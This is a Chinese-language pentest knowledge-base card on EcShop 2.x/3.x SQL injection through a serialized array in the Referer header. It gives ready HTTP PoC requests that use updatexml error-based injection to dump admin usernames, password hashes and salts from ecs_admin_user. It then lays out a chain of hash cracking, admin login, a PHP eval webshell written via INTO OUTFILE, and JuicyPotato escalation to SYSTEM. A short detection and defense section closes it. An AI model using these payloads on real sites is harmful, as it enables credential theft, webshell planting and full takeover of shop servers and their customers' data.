---
id: web-generic-sqli-ecshop-insert-ads-referer-updatexml-admin-credential
title: EcShop insert_ads 广告位 id/num 直接拼接 SQL：Referer 序列化数组注入 updatexml 报错读管理员账号与 salt，登录后台再写马
type: scenario
domain: web
path: web/generic/sqli
technique: ecshop-insert-ads-referer-sqli-updatexml
tags:
- php
- ecshop
- sqli
- updatexml
- error-based
- referer
- unserialize
- credential
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-20'
updated: '2026-11-20'
affected_versions: EcShop 2.x / 3.x（原文引用 payload 面向版本）
verification:
  verified_by: verifier-V976
  verified_at: '2026-11-20T21:11:32+08:00'
  notes: 已对照原文与 8/8 图核对：图 02/08 insert_ads 源码中 $arr['id'] 拼入 a.position_id = '...'、$arr['num'] 拼入 ORDER BY ... LIMIT，与卡内描述一致（08 为目标机变体 ORDER BY end_time desc，02 为 ORDER BY rnd，仅为同段代码不同小版本）；图 01 union payload 因 '' 重叠报 near '' 语法错误、图 03 updatexml 回显 XPATH syntax error、图 04 root@localhost GRANT ALL、图 05 secure_file_priv 为空、图 06 AntSword 连接成功、图 07 JuicyPotato 回显 nt authority\system，均与原文及卡内后续步骤一致。Referer 序列化数组到 $arr 的入口原文未展开，卡内 confidence=medium 并注明按 payload 行为推断合理。affected_versions 保留原文明确提到的 ecshop 2.x/3.x payload 面向版本；PoC 未在本机执行；dedup 与各 CMS 报错注入卡均 new/related，非重复。
url: /docs/web/generic/sqli/web-generic-sqli-ecshop-insert-ads-referer-updatexml-admin-credential/
draft: false
kb_aliases:
- EcShop SQL 注入
- EcShop 2.x/3.x
- insert_ads 注入
- 554fcae493e564ee0dc75bdf2ebf94caads
- updatexml 报错注入读管理员
- ecs_admin_user
---

## 一句话结论

EcShop 的广告位插入逻辑 `insert_ads($arr)` 把 `$arr['id']` 直接拼进 `a.position_id = '...'`、`$arr['num']` 拼进 `LIMIT`，而请求 Referer 中 `554fcae493e564ee0dc75bdf2ebf94caads|` 之后的 PHP 序列化数组可控制这个 `$arr`；在注入值末尾用 `#` 注释掉模板自带的闭合引号，即可用 `updatexml()` 报错注入读出 `ecs_admin_user` 的管理员用户名、密码哈希与 salt，继而登录后台。

## 原理

- **拼接点**：`insert_ads($arr)` 构造广告位查询 `... WHERE enabled = 1 AND start_time <= '$time' AND end_time >= '$time' AND a.position_id = '" . $arr['id'] . "' ORDER BY rnd LIMIT '" . $arr['num'] . "'`，`id` 虽处于引号内但未转义，`num` 直接进入 LIMIT，两者都可注入。
- **注入入口**：请求头 `Referer: <固定前缀>ads|a:2:{s:3:"num";...;s:2:"id";...;}` 中 `|` 后是 PHP 序列化格式的数组，EcShop 将其还原后作为 `$arr` 传给广告位插入函数，因此攻击者能同时控制 `num` 与 `id` 两个字段（原文以该 Referer payload 直接触发 SQL 报错确认入口）。
- **为什么要加 #**：直接在 `id` 里塞普通注入语句时，值末尾与 SQL 模板自带的 `'` 会形成 `''` 重叠且未被注释，MySQL 报 `near '' /* ORDER BY ... LIMIT */ union select ...` 语法错误；在注入串末尾加 `#` 注释掉模板剩余部分即可让语句成立。
- **报错注入**：`updatexml(1,concat(0x7e,(select ...),1)` 会把查询结果拼进 XPath 错误信息回显，单次回显约 32 字符；超过时用 `mid()`/`substr()` 分段抽取。原文用 `group_concat(user_name,0x7e,password)` 一次取用户名与密码哈希。
- **密码格式**：EcShop 后台密码为加盐哈希，salt 同样可通过报错注入从 `ecs_admin_user` 取出，再离线破解（原文解得弱口令）。
- **后续**：登录后台后利用其 SQL 查询功能（DB 账号具备 FILE/root 权限）执行 `select '<?php ... ?>' into outfile '<web目录>/x.php'` 写 WebShell；Windows 主机上再用 JuicyPotato 从 IIS 用户提权到 SYSTEM。

## 触发条件

- 目标为 EcShop 2.x/3.x，页面会触发广告位展示（`insert_ads` 被调用）。
- 攻击者可向该请求注入 Referer 头（浏览器直接访问/抓包改包均可）。
- 数据库账号权限足以读取 `ecs_admin_user`（通常默认即可）。

## 利用步骤

1. 抓取会展示广告位的页面请求，在 Referer 中放入 `554fcae493e564ee0dc75bdf2ebf94caads|a:2:{s:3:"num";s:3:"669";s:2:"id";s:103:"...";}`。
2. 注入值先验证闭合：`updatexml(1,concat(0x7e,(select 1),0x7e),1) #`，响应出现 XPATH 错误即成功。
3. 读管理员：`updatexml(1,concat(0x7e,(select group_concat(user_name,0x7e,password) from ecs_admin_user)),1) #`；长度不够时用 `mid((select ...),1,32)` 分段。
4. 取 salt（同表 salt 字段），离线破解密码哈希。
5. 后台登录后，用后台 SQL 查询确认 `secure_file_priv`；找可写且 Web 可访问目录，`select '<?php eval($_POST[cmd])?>' into outfile '<路径>'` 写马并连接。
6. 需要系统权限时，在 Windows 目标上用 JuicyPotato 等土豆家族从 IIS/服务账户提权到 SYSTEM。

## PoC

```http
GET /index.php HTTP/1.1
Host: target
Referer: 554fcae493e564ee0dc75bdf2ebf94caads|a:2:{s:3:"num";s:3:"669";s:2:"id";s:103:"updatexml(1,concat(0x7e,(select group_concat(user_name,0x7e,password) from ecs_admin_user)),1) #";}
```

```http
# 分段读取（示例）
Referer: 554fcae493e564ee0dc75bdf2ebf94caads|a:2:{s:3:"num";s:3:"669";s:2:"id";s:110:"updatexml(1,concat(0x7e,mid((select group_concat(user_name,0x7e,password) from ecs_admin_user),1,32),0x7e),1) #";}
```

## 变体与关联

- `num` 字段同样拼接进 LIMIT，可作第二条注入通道（布尔/时间盲注）。
- 公开的 EcShop 2.x/3.x RCE payload 试图用注入结果满足条件触发代码执行；本目标因引号闭合问题不成立，改为纯报错注入取数据。
- 原文后续的 `INTO OUTFILE` 写马与 JuicyPotato 提权分别属于通用 MySQL 写马与 DCOM 令牌提权场景，见 [[pentest-initial-access-mysql-weak-password-outfile-webshell]]、[[pentest-privilege-escalation-rotten-juicy-potato-dcom-ntlm-relay]]。
- 边界：EcShop 打过补丁、`insert_ads` 对 id 做 intval/参数化，或 WAF 拦截 Referer 中的序列化结构与 updatexml 关键字时失效。

## 检测与防御

- 检测：Referer 中出现 `ads|a:` 序列化结构、`updatexml`、`group_concat`、`ecs_admin_user` 等关键字；MySQL 报错日志出现 XPATH syntax error；随后同一来源访问后台登录/SQL 查询页。
- 防御：升级 EcShop 并对 `insert_ads` 的 id/num 做 intval 与参数化查询；WAF 检查 Referer 序列化载荷；后台 SQL 查询功能限制 DB 权限并禁用 FILE；管理员使用强口令，salt 与哈希不要可被注入读取。
